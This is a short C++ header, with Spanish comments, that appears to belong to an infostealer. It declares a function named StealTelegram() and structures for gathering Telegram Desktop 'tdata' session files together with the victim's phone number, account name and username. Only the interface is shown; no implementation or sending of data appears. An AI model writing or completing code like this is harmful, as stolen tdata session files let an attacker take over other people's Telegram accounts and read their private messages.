#pragma once
#include <string>
#include <vector>
#include <cstdint>

struct TgFile {
    std::string rel;                 // "tdata/D877.../map0" relativo a Telegram Desktop/
    std::vector<uint8_t> data;
};

struct TgOut {
    bool found = false;
    std::string tdataPath;           // ruta base detectada
    std::string phone;               // "+34123456789" o ""
    std::string account;             // "@user" o "Nombre Apellido" o ""
    std::string username;            // sin @, o ""
    int nfiles = 0;
    std::vector<TgFile> files;
    std::string summary;
};

TgOut StealTelegram();
